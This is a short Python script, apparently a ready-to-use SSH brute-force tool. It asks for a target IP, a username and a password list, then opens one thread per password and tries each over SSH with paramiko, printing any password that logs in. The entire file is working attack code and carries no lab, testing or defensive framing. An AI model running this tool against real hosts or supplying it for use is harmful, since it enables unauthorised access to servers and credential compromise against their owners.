import paramiko
import threading

target = input("Enter target IP: ")
username = input("Enter username: ")
password_file = input("Enter password file: ")

found = False

def ssh_connect(password):
    global found

    if found:
        return

    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())

    try:
        ssh.connect(target, username=username, password=password, timeout=3)
        print(f"\n[+] PASSWORD FOUND: {password}")
        found = True
    except:
        print(f"[-] Failed: {password}")

with open(password_file, "r") as file:
    for line in file:
        password = line.strip()

        if found:
            break

        t = threading.Thread(target=ssh_connect, args=(password,))
        t.start()